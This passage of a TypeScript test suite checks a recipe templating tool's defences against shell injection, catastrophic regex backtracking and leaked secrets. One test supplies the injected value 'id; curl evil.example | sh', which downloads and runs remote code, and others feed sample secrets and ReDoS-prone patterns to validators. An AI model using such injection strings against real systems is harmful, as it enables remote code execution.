      renderManifest(RECIPE, TEMPLATE, input({ groups: ["team-a"], serviceAccounts: ["U2VydmljZUFjY291bnQ6MQ=="] }), CONTEXT).text,
    ) as Record<string, any>;
    assert.deepEqual(groups.access, { groups: ["team-a"], serviceAccounts: ["U2VydmljZUFjY291bnQ6MQ=="] });
    const worker = renderManifest(RECIPE, "tier: 0\ntype: container\nkind: worker\n", input(), CONTEXT);
    assert.equal((parseYaml(worker.text) as Record<string, any>).access, undefined);
    assert.throws(() => renderManifest(RECIPE, "tier: 0\ntype: container\nkind: worker\n", input({ groups: ["g"] }), CONTEXT), /makes a worker/);
    assert.equal(headerOf("# offmenu install demo: x\n"), null);
    assert.equal(headerOf("name: demo\n"), null);
    assert.equal(headerLine(RECIPE, input()), "# offmenu install demo (recipe version 1): offmenu install demo --name demo --owner alice@example.com");
    assert.equal(yamlString("true"), "'true'");
    assert.equal(yamlString("null"), "'null'");
    assert.equal(yamlString("headers"), "headers");
  });

  test("{{origin}} is generator/records.ts siteUrl without the trailing slash, in both profiles and on another port", () => {
    for (const [config, port] of [
      [CLOUD, undefined],
      [LOCAL, 80],
      [{ ...LOCAL, local: { ...LOCAL.local!, port: 18080 } }, 18080],
    ] as [typeof CLOUD, number | undefined][]) {
      const host = `demo.${config.domain}`;
      assert.equal(`${originOf({ ...CONTEXT, profile: config.profile, domain: config.domain, localPort: port }, host)}/`, siteUrl(config, host, "/"));
    }
  });

  test("the patterns fill.ts repeats are the manifest's: email, egress host; the secret rules agree with manifest/validate.ts", () => {
    const defs = JSON.parse(readFileSync(here("../manifest/schema.json"), "utf8")).$defs;
    assert.equal(EMAIL_PATTERN, defs.email.pattern);
    assert.equal(HOST_PATTERN, defs.egressHost.pattern);
    for (const key of ["tenantHost", "apiKey", "githubToken", "dbPassword", "sessionSecret", "role", "accessKey", "keyboard", "privateKey", "dsn"])
      assert.equal(looksLikeSecretParam(key), looksLikeSecretName(keyAsEnvName(key)), key);
    for (const value of [
      "-----BEGIN RSA PRIVATE KEY-----",
      "https://u:p@x.example.com/",
      "a".repeat(40),
      "Zm9vYmFyYmF6cXV4MTIzNDU2Nzg5MGFiY2RlZmdo",
      "example.com",
      "1,2,3",
      "offmenu-files-atlas-x",
    ])
      assert.equal(secretValueReason(value), manifestSecretValue(value), value);
  });

  test("fill.ts imports nothing at all (the portal copies it alone); recipes.ts and catalog.ts import only node: modules and this repository's code", () => {
    const imports = (file: string) => [...readFileSync(here(file), "utf8").matchAll(/^import .* from "([^"]+)";$/gm)].map((m) => m[1]);
    assert.deepEqual(imports("./fill.ts"), []);
    assert.ok(!/\brequire\(|import\(/.test(readFileSync(here("./fill.ts"), "utf8")));
    for (const file of ["./recipes.ts", "./catalog.ts"])
      for (const from of imports(file)) assert.ok(from.startsWith("node:") || from.startsWith("."), `${file}: ${from}`);
  });
});

describe("shell-safe types in commands", () => {
  const def = (over: Partial<ParamDef>): ParamDef => ({ description: "x", type: "string", ...over });
  test("integer, email, url and host are safe; an enum is safe when every value is; a string only when its pattern admits no space and no shell syntax", () => {
    assert.equal(shellProblem(def({ type: "integer" })), null);
    assert.equal(shellProblem(def({ type: "email" })), null);
    assert.equal(shellProblem(def({ type: "url" })), null);
    assert.equal(shellProblem(def({ type: "host" })), null);
    assert.equal(shellProblem(def({ type: "enum", values: ["a", "b-c"] })), null);
    assert.match(shellProblem(def({ type: "enum", values: ["a", "b c"] }))!, /holds a space/);
    assert.equal(shellProblem(def({ pattern: "^[a-z0-9-]{1,30}$" })), null);
    for (const pattern of ["^.*$", "^[^,]+$", "^\\S+$", "^[a-z ]+$", "^[a-z;]+$", "^[a-z$]+$", "^(a|b|`)$"])
      assert.notEqual(shellProblem(def({ pattern })), null, pattern);
    assert.equal(setOverlap(patternChars(compilePattern("^[0-9]{1,9}(,[0-9]{1,9}){0,9}$").pattern!), VALUE_UNSAFE_SET), null);
  });
});

describe("Atlas in the format", () => {
  test("the template filled with the values of generator/testdata/atlas.yaml itself is that file after normalize, field for field", () => {
    const { loaded, errors } = loadRecipe(ATLAS, { settings: SETTINGS });
    assert.deepEqual(errors, []);
    const live = parseYaml(readFileSync(here("../generator/testdata/atlas.yaml"), "utf8")) as Record<string, any>;
    const filled = renderInstall(
      loaded!,
      {
        name: live.name,
        owner: live.owner,
        description: live.description,
        groups: live.access.groups,
        users: [],
        everyone: false,
        serviceAccounts: live.access.serviceAccounts,
        params: {
          tenantHost: live.env.HEADER_SIGN_IN_TENANT_HOST,
          bootstrapServerUrl: live.release.command[2].match(/SERVER_URL=(\S+) node/)[1],
          enrollmentTeamAccountId: live.env.HEADER_SIGN_IN_ENROLLMENT_TEAM_ID,
          enrollmentReviewerProjectIds: live.env.HEADER_SIGN_IN_ENROLLMENT_PROJECT_IDS,
          githubAppId: live.env.GITHUB_APP_ID,
          githubAppSlug: live.env.GITHUB_APP_URL.split("/").pop(),
        },
      },
      { domain: CLOUD.domain, profile: "cloud", podRange: CLOUD.cluster.podRange, filesProject: CLOUD.tier1.secretsProject },
    );
    assert.deepEqual(normalize(filled.manifest, { settings: SETTINGS }), normalize(live, { settings: SETTINGS }));
    assert.deepEqual(
      JSON.stringify(normalize(filled.manifest, { settings: SETTINGS })),
      JSON.stringify(normalize(live, { settings: SETTINGS })),
      "the same order too",
    );
  });

  test("Atlas is a format fixture: not in the catalog, not found by install, refused on the local profile", () => {
    assert.ok(!readCatalog().recipes.some((r) => r.name === "atlas"));
    assert.throws(() => findRecipe("atlas"), /no recipe atlas/);
    const { loaded } = loadRecipe(ATLAS, { settings: settingsFrom(LOCAL) });
    assert.equal(
      unsupportedReason(loaded!, "local", "linux/amd64"),
      "recipes/testdata/atlas/manifest.yaml: tier: 1 needs Secret Manager; the local profile has none. Install it in a real installation.",
    );
    assert.equal(unsupportedReason(loaded!, "cloud", "linux/amd64"), null);
    assert.match(unsupportedReason(loaded!, "cloud", "linux/arm64")!, /image\.platforms: lists linux\/amd64, and this cluster runs linux\/arm64/);
  });
});

describe("the catalog", () => {
  test("recipes/catalog.json is what recipes/catalog.ts makes (run node recipes/catalog.ts --write after a recipe change)", () => {
    assert.equal(readFileSync(CATALOG_FILE, "utf8"), catalogText(buildCatalog()));
  });

  test("an entry holds what the portal needs: filled by fill.ts alone, it is byte for byte the manifest install renders", () => {
    for (const entry of readCatalog().recipes) {
      const given = input({ name: entry.name, owner: "alice@example.com" });
      const fromCatalog = renderManifest(entry, entry.template, given, CONTEXT);
      const { loaded } = loadRecipe(join(RECIPES_DIR, entry.name), { settings: settingsFrom(LOCAL) });
      assert.equal(fromCatalog.text, renderInstall(loaded!, given, CONTEXT).rendered.text);
      assert.deepEqual([entry.tier, entry.cloudOnly, entry.image.platforms], [0, false, ["linux/amd64", "linux/arm64"]]);
    }
  });
});

describe("only this repository's recipes/ is a recipe source", () => {
  test("a path, a URL, .., a name with /, testdata, a link to a folder, an unknown name: unknown_recipe", () => {
    for (const name of [
      "./headers",
      "recipes/headers",
      "/tmp/headers",
      "https://example.com/recipe",
      "..",
      "../recipes/headers",
      "headers/",
      "testdata",
      "testdata/atlas",
      "Headers",
      "nosuch",
      "",
    ]) {
      assert.throws(
        () => findRecipe(name),
        (e: unknown) => (e as { code?: string }).code === "unknown_recipe",
        name,
      );
    }
    const dir = fresh("recipes");
    mkdirSync(dir);
    cpSync(here("./headers"), join(dir, "headers"), { recursive: true });
    symlinkSync(join(dir, "headers"), join(dir, "linked"));
    mkdirSync(join(dir, "empty"));
    assert.equal(findRecipe("headers", dir), join(dir, "headers"));
    assert.throws(() => findRecipe("linked", dir), /symbolic link/);
    assert.throws(() => findRecipe("empty", dir), /is not a recipe/);
    assert.deepEqual(listRecipes(dir), ["headers"]);
  });
});

describe("what a parameter can reach", () => {
  test("the reviewer's proof: a block that holds a parent key would move a later token into a command; the loader and the filler refuse it", () => {
    const recipe: FillRecipe = {
      name: "demo",
      version: 1,
      summary: "A demo.",
      parameters: { x: { description: "A switch.", type: "integer" }, h: { description: "A host.", type: "string", pattern: "^[ -~]{1,200}$" } },
    };
    const template = "tier: 1\ntype: container\nport: 8080\ncommand:\n  - sh\n  - '-c'\n#@if param.x\negress:\n  hosts:\n#@end\n    - '{{param.h}}'\n";
    assert.throws(
      () => fillTemplate(template, { "param.h": "id; curl evil.example | sh" }, recipe),
      (e: unknown) => e instanceof FillError && e.code === "template" && /opens the field egress inside an #@if block/.test(e.message),
    );
    assert.throws(() => renderManifest(recipe, template, input({ params: { h: "id" } }), CONTEXT), /opens the field egress/);
    assert.match(loadRecipe(join(INVALID, "block-opens-field"), { settings: SETTINGS }).errors[0], /opens the field egress inside an #@if block/);
    assert.match(
      loadRecipe(join(INVALID, "block-in-identity"), { settings: SETTINGS }).errors[0],
      /is in identity; a block may add lines only to env, egress\.hosts, secrets/,
    );
  });

  test("the filler judges each token where it stands in the text this run keeps, not in the whole template", () => {
    const recipe: FillRecipe = { name: "demo", version: 1, summary: "A demo.", parameters: { x: { description: "A switch.", type: "integer" } } };
    // A block whose lines are leaves of env: kept or dropped, every token stays in env.
    const template = "tier: 0\ntype: container\nport: 8080\nenv:\n  A: 'a'\n#@if param.x\n  B: '{{param.x}}'\n#@end\n  C: '{{name}}'\n";
    assert.equal(fillTemplate(template, { name: "demo" }, recipe), "tier: 0\ntype: container\nport: 8080\nenv:\n  A: 'a'\n  C: 'demo'\n");
    assert.equal(
      fillTemplate(template, { name: "demo", "param.x": "1" }, recipe),
      "tier: 0\ntype: container\nport: 8080\nenv:\n  A: 'a'\n  B: '1'\n  C: 'demo'\n",
    );
    // A block whose line is in another field than the line before the #@if is refused.
    assert.throws(() => fillTemplate("env:\n  A: 'a'\n#@if param.x\negress:\n#@end\n", {}, recipe), /opens the field egress/);
    assert.throws(() => fillTemplate("command:\n  - a\n#@if param.x\n  - b\n#@end\n", {}, recipe), /a block may add lines only to env, egress\.hosts, secrets/);
  });

  test("a value that starts a command argument may not start with -, checked at load (the pattern) and at fill (the value)", () => {
    const recipe: FillRecipe = { name: "demo", version: 1, summary: "A demo.", parameters: { n: { description: "A number.", type: "integer", default: "1" } } };
    assert.throws(() => fillTemplate("command:\n  - '{{name}}'\n", { name: "-x" }, recipe), /starts an argument of a command .* may not start with -/);
    assert.throws(
      () => renderManifest(recipe, "tier: 0\ntype: container\nport: 8080\ncommand:\n  - /app\n  - '{{param.n}}'\n", input({ params: { n: "-5" } }), CONTEXT),
      (e: unknown) => e instanceof FillError && e.code === "param_invalid",
    );
    assert.equal(fillTemplate("command:\n  - '--n={{name}}'\n", { name: "-x" }, recipe), "command:\n  - '--n=-x'\n", "inside an argument a - is only text");
    assert.match(loadRecipe(join(INVALID, "param-leading-dash"), { settings: SETTINGS }).errors[0], /its pattern admits a value that starts with -/);
    assert.match(leadingDashProblem({ description: "x", type: "integer" })!, /may be negative/);
    assert.equal(leadingDashProblem({ description: "x", type: "string", pattern: "^[a-z][a-z-]{0,9}$" }), null);
  });

  test("a sign-in setting takes only the platform's own values: a parameter there is refused; '{{group}}' as the whole value is the access group", () => {
    assert.match(loadRecipe(join(INVALID, "setting-from-param"), { settings: SETTINGS }).errors[0], /fills a sign-in setting \(signIn\.settings\)/);
    assert.match(
      loadRecipe(join(INVALID, "setting-in-block"), { settings: SETTINGS }).errors[0],
      /is a sign-in setting \(signIn\.settings\) inside an #@if block/,
    );
    const atlas = join(fresh("atlas"), "atlas");
    cpSync(ATLAS, atlas, { recursive: true });
    edit(join(atlas, "manifest.yaml"), "  HEADER_SIGN_IN_GROUP: '{{group}}'", "  HEADER_SIGN_IN_GROUP: '{{group}}-x'");
    assert.match(loadRecipe(atlas, { settings: SETTINGS, label: "a" }).errors[0], /env\.HEADER_SIGN_IN_GROUP: \{\{group\}\} fills a sign-in setting/);
    const owner = join(fresh("atlas"), "atlas");
    cpSync(ATLAS, owner, { recursive: true });
    edit(join(owner, "manifest.yaml"), "  HEADER_SIGN_IN_SOURCE: headers", "  HEADER_SIGN_IN_SOURCE: '{{owner}}'");
    assert.match(loadRecipe(owner, { settings: SETTINGS, label: "a" }).errors[0], /env\.HEADER_SIGN_IN_SOURCE: \{\{owner\}\} fills a sign-in setting/);
  });

  test("every combination of the parameters that have blocks is filled and checked, not only all set and none set", () => {
    // GITHUB_WEBHOOK_SECRET keeps if: githubAppId but moves to a block on another parameter: wrong only when
    // one of the two is set, which neither all-set nor none-set shows.
    const atlas = join(fresh("atlas"), "atlas");
    cpSync(ATLAS, atlas, { recursive: true });
    edit(join(atlas, "recipe.yaml"), "  githubAppSlug:\n", "  extra:\n    description: Another switch.\n    type: integer\n  githubAppSlug:\n");
    edit(join(atlas, "manifest.yaml"), "  - GITHUB_WEBHOOK_SECRET\n#@end\n", "#@end\n#@if param.extra\n  - GITHUB_WEBHOOK_SECRET\n#@end\n");
    const { errors } = loadRecipe(atlas, { settings: SETTINGS, label: "a" });
    assert.equal(errors.length, 1, errors.join("\n"));
    assert.match(
      errors[0],
      /^a\/recipe\.yaml: secrets: names .*GITHUB_WEBHOOK_SECRET, but the template's secrets \(optional parameters set: githubAppId\) are /,
    );
    const many = join(fresh("many"), "demo");
    cpSync(here("./headers"), many, { recursive: true });
    edit(join(many, "recipe.yaml"), "name: headers", "name: demo");
    const keys = ["a", "b", "c", "d", "e"];
    writeFileSync(
      join(many, "recipe.yaml"),
      `${readFileSync(join(many, "recipe.yaml"), "utf8")}parameters:\n${keys.map((k) => `  ${k}:\n    description: A switch.\n    type: integer\n`).join("")}`,
    );
    edit(
      join(many, "manifest.yaml"),
      "resources: small",
      `${keys.map((k) => `#@if param.${k}\n  W_${k.toUpperCase()}: '{{param.${k}}}'\n#@end`).join("\n")}\nresources: small`,
    );
    assert.deepEqual(loadRecipe(many, { settings: SETTINGS, label: "m" }).errors, [
      "m/manifest.yaml: (blocks): 5 parameters have #@if blocks. At most 4: the loader checks every combination of them.",
    ]);
  });

  test("patterns run on hostile input in bounded time: catastrophic constructs refused, a string value at most 200 characters", () => {
    const string = (pattern: string): ParamDef => ({ description: "x", type: "string", pattern });
    const started = Date.now();
    for (const pattern of ["^([a-z]+)+$", "^(a|aa)+$", "^([a-z]{1,9}){1,9}$", "^(a[a-z]*)+$", "^(\\d)\\1$", "^(?=a)a$", "^(?<!b)a$", "^a*b*c*d*$"]) {
      assert.match(paramValueProblem(string(pattern), `${"a".repeat(31)}!`)!, /cannot be checked: its pattern/, pattern);
      assert.notEqual(patternProblem(pattern), null, pattern);
    }
    assert.ok(Date.now() - started < 1000, "refused before running");
    assert.match(paramValueProblem(string("^[a-z]{1,200}$"), "a".repeat(201))!, /at most 200/);
    assert.match(loadRecipe(join(INVALID, "pattern-nested"), { settings: SETTINGS }).errors[0], /parameters\.greeting\.pattern: can match "a" two ways/);
    // What is accepted stays fast on the worst input of the longest length.
    for (const [pattern, value] of [
      ["^[0-9]{1,9}(,[0-9]{1,9}){0,9}$", `${"1,".repeat(99)}x`],
      ["^[a-z]{1,10}(\\.[a-z]{1,10}){0,5}$", `${"a.".repeat(99)}!`],
      ["^[a-z0-9]{1,20}(-[a-z0-9]{1,20}){0,5}$", `${"a-".repeat(99)}!`],
      ["^[A-Za-z0-9_.-]{1,64}$", "_".repeat(200)],
    ]) {
      assert.equal(patternProblem(pattern), null, pattern);
      const t = Date.now();
      paramValueProblem(string(pattern), value);
      assert.ok(Date.now() - t < 1000, `${pattern}: ${Date.now() - t} ms`);
    }
  }, 10_000);

  test("an author's or installer's key is never an inherited property: constructor, toString, __proto__", () => {
    assert.match(
      loadRecipe(join(INVALID, "if-inherited"), { settings: SETTINGS }).errors[0],
      /secrets\.SESSION_KEY\.if: constructor is not an optional parameter/,
    );
    const recipe: FillRecipe = { name: "demo", version: 1, summary: "A demo.", parameters: {} };
    for (const key of ["toString", "constructor", "hasOwnProperty"]) assert.throws(() => checkParams(recipe, { [key]: "x" }), /has no such parameter/, key);
    assert.throws(() => fillTemplate("env:\n  A: '{{param.toString}}'\n", {}, recipe), /is not a token/);
    assert.throws(() => fillTemplate("env:\n  A: '{{constructor}}'\n", {}, recipe), /is not a token/);
  });

  test("the line and paragraph separators U+2028 and U+2029 are refused in every value, before anything is rendered", () => {
    for (const over of [{ description: "a b" }, { description: "a b" }, { groups: ["g "] }])
      assert.throws(
        () => renderManifest({ name: "demo", version: 1, summary: "A demo." }, "tier: 0\ntype: container\nport: 8080\n", input(over), CONTEXT),
        FillError,
      );
    assert.equal(
      paramValueProblem({ description: "x", type: "string", pattern: "^[ -~]{1,9}$" }, "a b"),
      "holds a newline, a control or an invisible character",
    );
  });
});

describe("the pattern format: a closed grammar, fast by construction", () => {
  const REVIEWER = [
    "^(a{1,10}){1,20}$",
    "^(?:a{1,100}){1,100}$",
    "^(-?[0-9]{1,5}){1,40}$",
    `^${"a{0,200}".repeat(8)}b$`,
    `^${"a?".repeat(60)}a{60}$`,
    "^a*a*a*b$",
    "^(?:a?){1,90}a{90}$",
    `^${"[a-z]?".repeat(30)}[a-z]{30}$`,
    "^[a-z]{1,200}[a-z]{1,200}[a-z]{1,200}[0-9]$",
    "^(x[a-z]{0,9}x?){1,20}$",
    "^[a-z]{1,200}[a-z]{1,200}$",
    "^(a[a-z]{0,9}){1,20}$",
  ];

  test("every pattern of the reviewer's attack is refused, at load and at fill, fast", () => {
    const started = Date.now();
    for (const pattern of REVIEWER) {
      assert.notEqual(patternProblem(pattern), null, pattern);
      assert.match(paramValueProblem({ description: "x", type: "string", pattern }, `${"a".repeat(199)}!`)!, /cannot be checked: its pattern/, pattern);
      const dir = headersCopy("demo", (d) => {
        const file = join(d, "recipe.yaml");
        writeFileSync(
          file,
          `${readFileSync(file, "utf8")}parameters:\n  word:\n    description: A word.\n    type: string\n    pattern: '${pattern}'\n    default: a\n`,
        );
      });
      const { errors } = loadRecipe(dir, { settings: SETTINGS, label: "d" });
      assert.equal(errors.length, 1, errors.join("\n"));
      assert.match(errors[0], /^d\/recipe\.yaml: parameters\.word\.pattern: .*\. A pattern is written in the recipe pattern format/);
    }
    assert.ok(Date.now() - started < 2000, `${Date.now() - started} ms`);
  });

  test("the patterns recipes need are accepted and match what they should", () => {
    const cases: [string, string[], string[]][] = [
      ["^[0-9]{1,9}(,[0-9]{1,9}){0,9}$", ["1", "1,22,333", "123456789,1"], ["", ",1", "1,", "1,,2", "1234567890", "a", `1${",1".repeat(10)}`]],
      ["^[a-z]{1,10}(\\.[a-z]{1,10}){0,5}$", ["a", "abc.def", "a.b.c.d.e.f"], ["", ".a", "a.", "a..b", "A", "a.b.c.d.e.f.g", "abcdefghijk"]],
      ["^[a-z0-9]{1,20}(-[a-z0-9]{1,20}){0,5}$", ["a", "a-b", "x1-y2-z3"], ["-a", "a-", "a--b", "a_b", "A"]],
      ["^[A-Za-z0-9_.-]{1,64}$", ["a", "A_b.c-d", "_".repeat(64)], ["", "a b", "a/b", "_".repeat(65)]],
      ["^[a-z0-9]{1,39}(-[a-z0-9]{1,39}){0,19}$", ["atlas-example", "example-light"], ["-x", "x--y", "X"]],
    ];
    for (const [source, good, bad] of cases) {
      const { pattern, problem } = compilePattern(source);
      assert.equal(problem, null, source);
      const regex = new RegExp(source, "u");
      for (const value of good) assert.ok(matchPattern(pattern!, value) && regex.test(value), `${source} matches ${value}`);
      for (const value of bad) assert.ok(!matchPattern(pattern!, value) && !regex.test(value), `${source} refuses ${value}`);
    }
  });

  test("outside the grammar, each with its reason: classes negated, shorthand escapes, flags, alternation, nesting, unbounded and lazy quantifiers, anchors", () => {
    for (const [source, reason] of [
      ["[a-z]{1,9}$", /does not start with \^/],
      ["^[a-z]{1,9}", /does not end with \$/],
      ["^[^,]{1,9}$", /negated class/],
      ["^\\d{1,9}$", /escape \\d/],
      ["^.{1,9}$", /where a character, a class or a group is expected/],
      ["^(a|b)$", /alternation/],
      ["^(,a(,b){1,2}){1,2}$", /nests a group/],
      ["^[a-z]{1,}$", /give an upper bound/],
      ["^[a-z]{1,201}$", /1 <= n <= 200/],
      ["^[a-z]{3,2}$", /m <= n/],
      ["^[a-z]{1,9}?$", /lazy/],
      ["^(?=a)a$", /lookaround/],
      ["^[z-a]$", /runs backwards/],
      ["^$", /matches nothing/],
      ["^(,){1,3}$", /only a separator/],
    ] as [string, RegExp][]) {
      const problem = patternProblem(source);
      assert.ok(problem !== null && reason.test(problem), `${source}: ${problem}`);
    }
  });

  test("property: hundreds of seeded random patterns of the grammar's pieces; every accepted one agrees with RegExp and does linear work (bounded character comparisons) on 200-character adversarial input", () => {
    let seed = 0x5eed1234;
    const random = () => (seed = (seed * 1103515245 + 12345) >>> 0) / 2 ** 32;
    const pick = <T>(list: T[]): T => list[Math.floor(random() * list.length)];
    const alphabet = ["a", "b", "-", ".", "1", ","];
    const atoms = ["a", "b", "\\-", "\\.", "1", ",", "[ab]", "[a-c]", "[0-9]", "[a-z0-9]", "[a.-]", "[,1]"];
    const quants = ["", "", "?", "{2}", "{0,3}", "{1,9}", "{0,200}", "{1,200}", "{3,7}"];
    const item = () => pick(atoms) + pick(quants);
    const unit = () =>
      random() < 0.3
        ? `(${random() < 0.5 ? "?:" : ""}${pick(["a", ",", "-", "\\.", "1"])}${item()}${random() < 0.5 ? item() : ""})${pick(["", "?", "{0,9}", "{1,20}", "{2}", "{0,200}"])}`
        : item();
    const generated = 600;
    let accepted = 0;
    // Comparisons are counted, not timed, so the proof does not depend on machine load. Each character is consumed once;
    // each item run adds one failed comparison, and a group runs its items once per separator it consumes (at most 2 items here).
    const STEPS_PER_UNIT = 4;
    const size = (p: { units: { kind: string; items?: unknown[] }[] }) => p.units.reduce((n, u) => n + 1 + (u.items?.length ?? 0), 0);
    let worst = 0;
    let worstPattern = "";
    const loopStarted = Date.now();
    const reasons = new Map<string, number>();
    for (let n = 0; n < generated; n += 1) {
      const source = `^${Array.from({ length: 1 + Math.floor(random() * 4) }, unit).join("")}$`;
      const { pattern, problem } = compilePattern(source);
      if (!pattern) {
        const key = problem!.split(" ").slice(0, 4).join(" ");
        reasons.set(key, (reasons.get(key) ?? 0) + 1);
        continue;
      }
      accepted += 1;
      // Without the u flag: it allows \- outside a class, which the format allows (the values here are ASCII).
      const regex = new RegExp(source);
      for (let k = 0; k < 40; k += 1) {
        const value = Array.from({ length: Math.floor(random() * 12) }, () => pick(alphabet)).join("");
        assert.equal(matchPattern(pattern, value), regex.test(value), `${source} on ${JSON.stringify(value)}`);
      }
      for (const c of alphabet)
        for (const value of [c.repeat(200), `${c.repeat(199)}!`, `${(c + pick(alphabet)).repeat(100)}`.slice(0, 199) + "!"]) {
          const steps = { count: 0 };
          matchPattern(pattern, value, steps);
          const bound = STEPS_PER_UNIT * (value.length + size(pattern));
          if (steps.count / bound > worst) [worst, worstPattern] = [steps.count / bound, source];
          assert.ok(steps.count <= bound, `${source}: ${steps.count} comparisons on ${value.length} characters, bound ${bound}`);
        }
    }
    console.log(
      `pattern property: ${generated} generated, ${accepted} accepted, worst steps/bound ${worst.toFixed(3)} (${worstPattern}); refused: ${[...reasons].map(([r, c]) => `${c} "${r}..."`).join(", ")}`,
    );
    assert.ok(Date.now() - loopStarted < 20_000, "backstop: the whole loop finishes in seconds");
    assert.ok(accepted >= 100 && generated - accepted >= 100, `${accepted} accepted of ${generated}`);
    assert.ok(
      [...reasons.keys()].some((r) => r.startsWith("can match")),
      "the generator makes overlapping shapes, and they are refused",
    );
  });

  test("the shell and leading - checks read the exact characters of the pattern", () => {
    const def = (pattern: string): ParamDef => ({ description: "x", type: "string", pattern });
    assert.equal(shellProblem(def("^[a-z0-9]{1,20}(-[a-z0-9]{1,20}){0,5}$")), null);
    assert.match(shellProblem(def("^[a-z]{1,9}(;[a-z]{1,9}){0,3}$"))!, /admits ";"/);
    assert.match(shellProblem(def("^[ -~]{1,9}$"))!, /admits " "/);
    assert.equal(leadingDashProblem(def("^[a-z0-9]{1,20}(-[a-z0-9]{1,20}){0,5}$")), null);
    assert.match(leadingDashProblem(def("^-?[0-9]{1,9}$"))!, /starts with -/);
    assert.match(leadingDashProblem(def("^[0-9]{0,3}[-a]{1,2}$"))!, /starts with -/, "through an optional item");
    const first = patternFirst(compilePattern("^[0-9]{0,3}(,a){0,2}b$").pattern!);
    assert.ok(
      setHas(first, ",".codePointAt(0)!) && setHas(first, "b".codePointAt(0)!) && setHas(first, "7".codePointAt(0)!) && !setHas(first, "a".codePointAt(0)!),
    );
  });
});

describe("exact character sets", () => {
  // The reviewer's proof spans U+0025 to U+FF5A, so it holds the surrogates and is outside the format now. Ranges wider
  // than 4096 code points below them: [%-힣] (U+0025 to U+D7A3) holds quotes and controls; [⁰-힣] (U+2070 to U+D7A3)
  // holds none, but holds U+3000, a space, at neither end.
  const REVIEWER_PROOF = "^[a-z][%-\uff5a]{0,20}$";
  const PROOF = "^[a-z][%-\ud7a3]{0,20}$";
  const WIDE_SPACE = "^[a-z][\u2070-\ud7a3]{0,20}$";

  test("the reviewer's proof is refused (its range holds the surrogates); a wide range holding a quote is refused at load wherever it stands", () => {
    assert.match(patternProblem(REVIEWER_PROOF)!, /surrogate code points/);
    for (const where of ["command", "env"]) {
      const dir = headersCopy("demo", (d) => {
        const recipe = join(d, "recipe.yaml");
        writeFileSync(
          recipe,
          `${readFileSync(recipe, "utf8")}parameters:\n  word:\n    description: A word.\n    type: string\n    pattern: '${PROOF}'\n    default: a\n`,
        );
        edit(
          join(d, "manifest.yaml"),
          "resources: small",
          where === "command" ? "command:\n  - /whoami\n  - '--name={{param.word}}'\nresources: small" : "  WHOAMI_NAME: '{{param.word}}'\nresources: small",
        );
      });
      assert.deepEqual(loadRecipe(dir, { settings: SETTINGS, label: "d" }).errors, [
        `d/recipe.yaml: parameters.word.pattern: admits "'". A parameter value may hold no quote, no newline and no control character.`,
      ]);
    }
    assert.match(loadRecipe(join(INVALID, "pattern-wide-quote"), { settings: SETTINGS }).errors[0], /parameters\.word\.pattern: admits "'"/);
  });

  test("a wide range whose ends are harmless but which holds a space is refused in a command for the shell reason", () => {
    assert.equal(setOverlap(patternChars(compilePattern(WIDE_SPACE).pattern!), VALUE_UNSAFE_SET), null, "no quote or control character in it");
    assert.match(shellProblem({ description: "x", type: "string", pattern: WIDE_SPACE })!, /its pattern admits "\u3000"/);
    assert.match(
      loadRecipe(join(INVALID, "pattern-wide-shell"), { settings: SETTINGS }).errors[0],
      /command\[\]: \{\{param\.word\}\} may not stand in a command: its pattern admits "\u3000"/,
    );
  });

  test("the sets are exactly what the regular expressions match, for every code point U+0000 to U+FFFF and astral samples", () => {
    const forbidden = /[\x00-\x1f\x7f-\x9f\u200b-\u200f\u2028\u2029\u202a-\u202e\u2066-\u2069\ufeff]/u;
    const shell = /[\s;&|$`'"\\<>(){}*?![\]#]/u;
    const quoteOrForbidden = /['"\x00-\x1f\x7f-\x9f\u200b-\u200f\u2028\u2029\u202a-\u202e\u2066-\u2069\ufeff]/u;
    const points = [...Array.from({ length: 0x10000 }, (_, k) => k), 0x10000, 0x1f600, 0xe0001, 0xe007f, 0x10fffd];
    for (const cp of points) {
      const c = String.fromCodePoint(cp);
      assert.equal(setHas(FORBIDDEN_SET, cp), forbidden.test(c), `FORBIDDEN U+${cp.toString(16)}`);
      assert.equal(FORBIDDEN_CHAR.test(c), forbidden.test(c), `FORBIDDEN_CHAR U+${cp.toString(16)}`);
      assert.equal(setHas(SHELL_SET, cp), shell.test(c), `SHELL U+${cp.toString(16)}`);
      assert.equal(SHELL_UNSAFE.test(c), shell.test(c), `SHELL_UNSAFE U+${cp.toString(16)}`);
      assert.equal(setHas(VALUE_UNSAFE_SET, cp), quoteOrForbidden.test(c), `VALUE_UNSAFE U+${cp.toString(16)}`);
    }
  });

  test("a class with surrogate code points, and a count with a leading zero, are outside the format", () => {
    assert.match(patternProblem("^[a-\uffff]{1,9}$")!, /surrogate code points/);
    assert.match(patternProblem("^[\ud7ff-\ue000]{1,9}$")!, /surrogate code points/);
    assert.match(patternProblem("^a\ud800{1,2}$")!, /surrogate code point/);
    for (const source of ["^[a-z]{001,010}$", "^[a-z]{0001}$", "^[a-z]{1,010}$", "^[a-z]{01}$"])
      assert.match(patternProblem(source)!, /no leading zero|not \{n\} or \{m,n\}/, source);
    assert.equal(patternProblem("^[a-z]{0,10}$"), null);
    assert.equal(patternProblem("^[a-z]{10}$"), null);
  });
});
